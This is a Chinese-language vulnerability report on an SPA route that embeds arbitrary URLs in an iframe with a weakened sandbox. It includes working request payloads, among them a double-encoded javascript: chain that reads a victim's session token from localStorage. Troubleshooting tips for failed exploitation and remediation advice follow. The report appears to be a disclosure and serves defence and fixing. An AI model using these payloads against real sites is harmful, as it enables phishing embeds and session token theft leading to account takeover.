# WG-lobby 系 SPA /home/service-iframe：任意 http(s) URL 内嵌 + sandbox 组合失效

## 一句话

`/home/service-iframe?url=<经过 URL 编码的绝对 http(s) 地址>` 把 query 里的 `url` 经 `decodeURIComponent` 后只做 `/^https?:\/\//i` 判断，就原样写入 `<iframe src>`。因此任意第三方页面可被嵌在受信域路径下（地址栏仍是目标域名，标题"在线客服"）；而 iframe 的 `sandbox` 同时开启 `allow-scripts` + `allow-same-origin`，浏览器原生告警 "can escape its sandboxing"，同源 frame 等效无沙箱。

影响分两层：

1. **受信域内任意内嵌**：可挂钓鱼/伪装页，地址栏显示目标域。
2. **sandbox 包装器失效**：若 `url` 指向同源页面，且该页面存在脚本执行原语（本项目为 `/pages/open/index.html?to=javascript:...`），脚本在目标源内执行，可读受害者 localStorage 中的明文令牌，构成单链 ATO 链的一环。

> 注意边界：本入口自身被 `^https?://` 门控，`javascript:` / `data:` 直接传参会被拒绝并回退 `/`。源内脚本执行原语来自既有 finding 10805，本条按"受信域内任意内嵌 + sandbox 失效包装器"定级，不重复计 ATO 影响。

## 前置条件

- 受害者浏览器已登录目标站（localStorage 中存在 `web__lobby__persisted__token`，内含明文 `jwt_token` / `userkey`，站点以 `newjwt` 头使用）。
- SPA 能正常 boot/hydration。测试环境只放行目标域与本地监听、域外 API 全部 route abort，约 20–25s 内路由完成。
- 验证"外部页被内嵌"需要一个你可控的监听。注意：**https 页面嵌 http 外站会被混合内容拦截**；实测用 `http://127.0.0.1:<port>` 是因为 localhost 被视为 potentially trustworthy。真实外站请用 `https://`。
- 若用 headless 浏览器，需允许 iframe 内脚本执行并等待 hydration。

## 复现步骤

### 1) 外部页面内嵌（证明 url 参数可控）

```http
GET /home/service-iframe?url=http%3A%2F%2F127.0.0.1%3A18086%2Fdirect.html HTTP/1.1
Host: <TARGET>
User-Agent: <浏览器 UA>
```

判据：

- 返回 200 SPA 壳；DOM 出现
  ```html
  <iframe src="http://127.0.0.1:18086/direct.html"
          sandbox="allow-scripts allow-same-origin allow-forms allow-popups allow-popups-to-escape-sandbox allow-modals allow-downloads"
          class="_iframe_1a77v_89">
  ```
- 本地监听收到 `GET /direct.html`，请求头 `Sec-Fetch-Dest: iframe`、`Sec-Fetch-Site: cross-site`。
- frame 内 `origin` 为外部源，`parent.document.title` 抛 `SecurityError`（跨源隔离仍在，说明内嵌的是真外部页）。

### 2) 同源 frame 内执行脚本并读令牌（sandbox 组合失效）

把 `url` 指向同源的存在 `to=` 跳转原语的页面：

```http
GET /home/service-iframe?url=https%3A%2F%2F<TARGET>%2Fpages%2Fopen%2Findex.html%3Fto%3Djavascript%253Avoid%2528document.title%253DlocalStorage.getItem%2528%2527web__lobby__persisted__token%2527%2529%2529 HTTP/1.1
Host: <TARGET>
```

解码后内层地址为：

```
https://<TARGET>/pages/open/index.html?to=javascript%3Avoid(document.title%3DlocalStorage.getItem('web__lobby__persisted__token'))
```

判据：

- 约 23s 后 iframe 出现，其 `sandbox` 属性同上；
- frame `origin=https://<TARGET>`；
- frame `document.title` 回显序列化后的令牌对象，例如
  `{"tokenInfos":{"session_key":"<REDACTED>","jwt_token":"<REDACTED>","userkey":"<REDACTED>",...}}`；
- 控制台出现浏览器原生告警：`An iframe which has both allow-scripts and allow-same-origin for its sandbox attribute can escape its sandboxing.`

### 3) 阴性对照

- 不带 `url` 访问 `/home/service-iframe`：组件 `c.value=''` 后调用 `router.back()`，最终 `route={name:'game',path:'/'}`，**不创建 iframe**。
- `url=javascript%3A...`：被 `/^https?:\/\//i` 拒绝，回退 `/`，无 iframe、无脚本执行。
- `url=data%3Atext%2Fhtml%2C...`：同上被拒。
- `https://<TARGET>@127.0.0.1` 变体：Chrome 以 "embedded credentials" 拦截。

## 判定逻辑

| 观察 | 结论 |
|---|---|
| `url` 原样出现在 iframe `src`，外部监听收到请求 | 任意 URL 内嵌成立 |
| 外部 frame 读 parent 抛 SecurityError | 确为跨源内嵌，不是同源伪装 |
| 同源 frame 内脚本执行且读到 localStorage | sandbox `allow-scripts`+`allow-same-origin` 组合失效 |
| 无参/javascript:/data: 均不创建 iframe | 排除"进路由即触发"的假阳性，明确入口边界 |

## 失败常见原因

1. **没做 URL 编码 / 二次编码错误**：`url` 必须整体 URL-encode；内层 `to` 参数还要再编码一层（`javascript:` → `javascript%3A`，再编码成 `%253A`）。
2. **hydration 未完成**：SPA 路由要等 boot，headless 下 20–25s 才出 iframe；过早取 DOM 会误判为不触发。
3. **混合内容拦截**：https 页面嵌 `http://` 公网地址会被浏览器拦；只有 localhost/127.0.0.1 例外。内嵌验证请用 https 外站或本地监听。
4. **直接传 javascript:***：本入口会被 `^https?://` 拒绝并 `router.back()`，必须走同源页面 + `to=` 原语这条链。
5. **路由名/组件变更**：不同 theme 包或版本里 service-iframe 的组件类名、参数名可能不同；以线上 chunk 为准（本次线上 chunk 与本地副本一致：len=1210, md5=5976f2118a71534c60d71ae6d06e374c）。
6. **只看到 200 空壳**：SPA 返回 200 不代表 iframe 已建，需在浏览器里取 DOM/console。

## 修复视角

- 不要接受任意 URL：改用白名单域名 + 路径校验，或服务端签发一次性映射 id。
- 若必须内嵌第三方，sandbox 去掉 `allow-same-origin`（或去掉 `allow-scripts`），二者不可同时给。
- 禁止同源页面承载 `to=javascript:` 这类跳转原语。
- 令牌不要以明文放 localStorage（XSS/同源脚本可直接读）。